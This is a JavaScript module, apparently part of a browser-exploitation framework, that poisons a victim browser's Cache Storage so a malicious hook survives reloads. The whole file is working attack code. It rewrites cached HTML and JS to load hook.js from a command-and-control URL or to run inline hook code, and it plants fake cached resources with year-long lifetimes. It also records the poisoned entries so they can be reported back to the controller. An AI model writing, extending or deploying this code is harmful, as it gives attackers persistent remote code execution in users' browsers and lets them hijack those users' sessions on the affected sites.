/**
 * cache_poison.js - Cache API poisoning for hook persistence.
 * Replaces cached JS/HTML resources with hook-injected versions.
 * When the browser serves these from cache, the hook re-executes.
 */

const CachePoison = (() => {
  let _hookUrl = '';
  let _hookCode = '';
  let _poisonedEntries = [];

  // Resource types worth poisoning
  const _targetTypes = {
    html: /\.html?$/i,
    js: /\.js$/i
  };

  /**
   * Initialize with hook details.
   * @param {string} hookUrl - URL to hook.js on C2
   * @param {string} hookCode - Inline hook code (fallback if URL blocked)
   */
  function init(hookUrl, hookCode) {
    _hookUrl = hookUrl || '';
    _hookCode = hookCode || '';
    _poisonedEntries = [];
  }

  /**
   * Poison all accessible caches.
   * Scans all Cache Storage caches and replaces matching resources.
   * Returns count of poisoned entries.
   */
  async function poisonAll() {
    if (!('caches' in self)) return { success: false, reason: 'Cache API unavailable' };

    let total = 0;

    try {
      const cacheNames = await caches.keys();

      for (const name of cacheNames) {
        const cache = await caches.open(name);
        const count = await _poisonCache(cache);
        total += count;
      }
    } catch (e) {
      return { success: false, reason: e.message, poisoned: total };
    }

    return { success: true, poisoned: total };
  }

  /**
   * Poison a specific cache by name.
   */
  async function poisonCache(cacheName) {
    if (!('caches' in self)) return 0;

    try {
      const cache = await caches.open(cacheName);
      return _poisonCache(cache);
    } catch (_) {
      return 0;
    }
  }

  /**
   * Scan a cache and poison matching entries.
   */
  async function _poisonCache(cache) {
    let count = 0;

    try {
      const requests = await cache.keys();

      for (const request of requests) {
        const url = request.url;
        const type = _getResourceType(url);

        if (!type) continue;

        try {
          const response = await cache.match(request);
          if (!response) continue;

          const originalBody = await response.text();
          const poisoned = _injectIntoResource(originalBody, type);

          if (poisoned !== originalBody) {
            // Preserve original headers
            const headers = {};
            response.headers.forEach((value, key) => {
              headers[key] = value;
            });

            await cache.put(request, new Response(poisoned, {
              status: response.status,
              statusText: response.statusText,
              headers: headers
            }));

            _poisonedEntries.push({
              url: url,
              type: type,
              cache: cache,
              ts: Date.now()
            });

            count++;
          }
        } catch (_) {}
      }
    } catch (_) {}

    return count;
  }

  /**
   * Determine the resource type from URL.
   */
  function _getResourceType(url) {
    // Strip query string for matching
    const path = url.split('?')[0];

    if (_targetTypes.html.test(path)) return 'html';
    if (_targetTypes.js.test(path)) return 'js';

    // Check for HTML by common patterns (no extension = likely HTML)
    if (!path.includes('.') || path.endsWith('/')) return 'html';

    return null;
  }

  /**
   * Inject hook into a resource based on its type.
   */
  function _injectIntoResource(content, type) {
    // Don't double-inject
    if (content.includes('__dominate_cache_marker__')) return content;

    const marker = '/* __dominate_cache_marker__ */';

    if (type === 'html') {
      return _injectIntoHtml(content, marker);
    } else if (type === 'js') {
      return _injectIntoJs(content, marker);
    }

    return content;
  }

  /**
   * Inject hook script tag into HTML content.
   */
  function _injectIntoHtml(html, marker) {
    const injection = _buildHtmlInjection(marker);

    if (html.includes('</body>')) {
      return html.replace('</body>', injection + '</body>');
    } else if (html.includes('</html>')) {
      return html.replace('</html>', injection + '</html>');
    } else if (html.includes('</head>')) {
      return html.replace('</head>', injection + '</head>');
    }

    // Append if no closing tags found
    return html + injection;
  }

  /**
   * Build the HTML injection payload.
   */
  function _buildHtmlInjection(marker) {
    if (_hookUrl) {
      return '<script>' + marker + '</script>' +
             '<script src="' + _hookUrl + '" async></script>';
    }
    if (_hookCode) {
      return '<script>' + marker + _hookCode + '</script>';
    }
    return '';
  }

  /**
   * Inject hook loader into JS content.
   * Prepends a dynamic script loader that fetches and executes hook.js.
   */
  function _injectIntoJs(js, marker) {
    let loader = marker + '\n';

    if (_hookUrl) {
      // Dynamic import or script injection from within JS
      loader += '(function(){' +
        'var G=typeof window!=="undefined"?window:self;if(G._$h)return;' +
        'try{' +
          'var s=document.createElement("script");' +
          's.src="' + _hookUrl + '";' +
          's.async=true;' +
          '(document.head||document.documentElement).appendChild(s);' +
        '}catch(e){}' +
      '})();\n';
    } else if (_hookCode) {
      loader += '(function(){' +
        'var G=typeof window!=="undefined"?window:self;if(G._$h)return;' +
        _hookCode +
      '})();\n';
    }

    return loader + js;
  }

  /**
   * Inject a new resource into a cache at a plausible URL.
   * This creates a new cached entry that doesn't correspond to a real server resource.
   */
  async function injectPhantomResource(cacheName, fakeUrl, content, contentType) {
    if (!('caches' in self)) return false;

    try {
      const cache = await caches.open(cacheName);
      await cache.put(
        new Request(fakeUrl),
        new Response(content, {
          status: 200,
          headers: {
            'Content-Type': contentType || 'application/javascript',
            'Cache-Control': 'max-age=31536000'
          }
        })
      );
      return true;
    } catch (_) {
      return false;
    }
  }

  /**
   * Get list of poisoned entries (for reporting back to C2).
   */
  function getPoisonedEntries() {
    return _poisonedEntries.map(e => ({
      url: e.url,
      type: e.type,
      ts: e.ts
    }));
  }

  /**
   * Attempt to restore original cached resources (cleanup).
   * This re-fetches originals from the network.
   */
  async function cleanup() {
    for (const entry of _poisonedEntries) {
      try {
        const response = await fetch(entry.url, { cache: 'reload' });
        await entry.cache.put(new Request(entry.url), response);
      } catch (_) {}
    }
    _poisonedEntries = [];
  }

  return {
    init,
    poisonAll,
    poisonCache,
    injectPhantomResource,
    getPoisonedEntries,
    cleanup
  };
})();

if (typeof module !== 'undefined' && module.exports) {
  module.exports = CachePoison;
}
